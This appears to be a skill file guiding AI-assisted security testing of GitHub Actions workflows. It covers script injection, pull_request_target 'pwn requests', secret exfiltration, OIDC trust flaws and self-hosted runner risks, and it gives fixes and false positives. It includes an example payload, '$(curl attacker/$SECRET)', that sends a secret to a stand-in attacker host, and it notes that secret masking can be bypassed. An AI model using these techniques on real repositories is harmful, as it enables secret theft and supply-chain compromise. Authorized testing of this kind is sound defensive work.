---
name: github_actions
description: GitHub Actions CI/CD security testing for script injection, pwn requests, secret exfiltration, and OIDC/permission misconfig
---

# GitHub Actions

Security testing for GitHub Actions CI/CD workflows. Workflows execute on triggers from potentially untrusted contributors and have access to secrets, tokens, and cloud identities. Focus on script injection via untrusted context, dangerous `pull_request_target`/workflow_run patterns ("pwn requests"), secret exfiltration, and over-broad `GITHUB_TOKEN`/OIDC permissions.

## Attack Surface

**Workflow Definitions** (`.github/workflows/*.yml`)
- Triggers: `pull_request`, `pull_request_target`, `issue_comment`, `workflow_run`, `workflow_dispatch`, `schedule`
- Expressions/context: `${{ github.* }}`, especially `github.event.*` (attacker-controllable)
- `run:` steps, `actions/checkout`, third-party actions, reusable workflows
- `GITHUB_TOKEN` permissions, `secrets`, OIDC (`id-token`), self-hosted runners

## High-Value Targets

- Workflows interpolating `github.event.*` into `run:` (script injection)
- `pull_request_target`/`workflow_run` checking out and running PR code with secrets
- Over-permissioned `GITHUB_TOKEN` (`write-all`) / broad OIDC cloud trust
- Self-hosted runners on public repos (persistence/RCE)
- Cache/artifact poisoning between workflows

## Reconnaissance

- Read `.github/workflows/` and referenced reusable workflows/composite actions
- Identify triggers (esp. `pull_request_target`, `workflow_run`, `issue_comment`)
- grep for `${{ github.event.` inside `run:`/script blocks (injection)
- Note `permissions:` blocks (or absence → default), `secrets` usage, `id-token: write`
- Check pinned vs floating action versions (`@v3` vs SHA), third-party action trust
- Detect self-hosted runner labels (`runs-on: self-hosted`)

## Key Vulnerabilities

### Script Injection (untrusted context)

- `run: echo "${{ github.event.issue.title }}"` — attacker controls title/body/branch/PR
- Injectable contexts: `github.event.pull_request.title/body/head.ref`, `issue.title/body`, `comment.body`, `head_commit.message`, `pull_request.head.label`
- Payload in a PR title/branch like `$(curl attacker/$SECRET)` executes in the runner shell
- Fix: pass via `env:` and use `"$VAR"`, not direct `${{ }}` interpolation

### Pwn Requests (`pull_request_target` / `workflow_run`)

- `pull_request_target` runs in the base-repo context WITH secrets, but if it checks out PR HEAD and runs build/test/scripts, attacker code runs with secrets
- `workflow_run` triggered by a fork PR then using its artifacts/code with elevated token
- Checking out `github.event.pull_request.head.sha` then executing it (`npm install`, build) → RCE with secrets

### Secret & Token Exfiltration

- Print/encode secrets to logs (masking is bypassable via encoding/splitting)
- Exfiltrate `GITHUB_TOKEN`, cloud creds, or env to attacker endpoint
- Malicious/compromised third-party action stealing `${{ secrets }}` or `$GITHUB_TOKEN`
- Dependency confusion / install-time scripts in CI (load skill `dependency_confusion`)

### Permission & OIDC Misconfig

- `permissions: write-all` (or default broad token) enabling repo/package/release writes
- OIDC cloud role trust policy too loose (`sub` wildcards, missing `aud`/`repo` conditions) → assume cloud roles from any workflow/fork
- `GITHUB_TOKEN` used to push, approve, or modify protected branches

### Runner & Supply-Chain Issues

- Self-hosted runners on public repos: fork PRs run attacker code on your infra (persistence)
- Unpinned actions (mutable tags) → supply-chain swap
- Cache poisoning: write malicious cache consumed by privileged jobs
- Artifact poisoning across `workflow_run`

## Testing Methodology

1. **Inventory workflows** - Triggers, permissions, secrets, OIDC, runners, third-party actions
2. **Script injection** - Find `${{ github.event.* }}` in `run:` blocks; craft PR/issue/comment payloads
3. **Pwn request review** - `pull_request_target`/`workflow_run` that checkout+execute PR code with secrets
4. **Token/OIDC** - Assess `permissions` scope and OIDC trust conditions (`sub`/`repo`/`aud`)
5. **Action trust** - Unpinned/forked third-party actions; review their source
6. **Runners** - Self-hosted on public repos; cache/artifact flows
7. **Exfil proof** - Demonstrate (in an authorized repo) secret/token reachability via injection

## Validation

1. For injection, show attacker-controlled context executing a command in the runner (OAST/benign)
2. For pwn requests, show fork PR code running with access to secrets/token
3. For OIDC/permissions, show ability to assume a cloud role or perform a write the trigger shouldn't allow
4. Document the workflow file, trigger, and exact payload (use a controlled test repo)

## False Positives

- `github.event.*` passed via `env:` and referenced as `"$VAR"` (not interpolated into shell)
- `pull_request` (not `_target`) for untrusted PRs — runs without secrets by default
- `pull_request_target` that does NOT checkout/execute PR code
- Least-privilege `permissions:` and tightly-scoped OIDC trust (`repo:org/name:ref`)
- Actions pinned to full commit SHAs from trusted sources

## Impact

- RCE in CI with access to secrets, `GITHUB_TOKEN`, and cloud identities
- Source/artifact/release tampering → supply-chain compromise
- Cloud account compromise via abused OIDC trust
- Persistence on self-hosted runners

## Pro Tips

1. Grep every `run:` for `${{ github.event.` — direct interpolation of titles/branches/comments is the top bug
2. `pull_request_target` + checkout of PR HEAD + execute = classic "pwn request" with secrets
3. Default/`write-all` `GITHUB_TOKEN` plus injection escalates to repo writes/releases
4. OIDC trust policies must pin `repo`/`ref`/`aud`; wildcards let forks assume cloud roles
5. Self-hosted runners on public repos let fork PRs run code on your infrastructure
6. Pin third-party actions to SHAs; mutable tags are a supply-chain risk
7. Secret masking is bypassable via encoding — treat any secret-in-logs path as exfiltration

## Summary

GitHub Actions runs partly-untrusted input with access to secrets and cloud identities, so script injection, pwn-request patterns, and over-broad token/OIDC permissions lead to CI RCE and supply-chain compromise. Never interpolate untrusted context into shells, avoid executing PR code in privileged triggers, apply least-privilege tokens and tightly-scoped OIDC, and pin actions and runners.
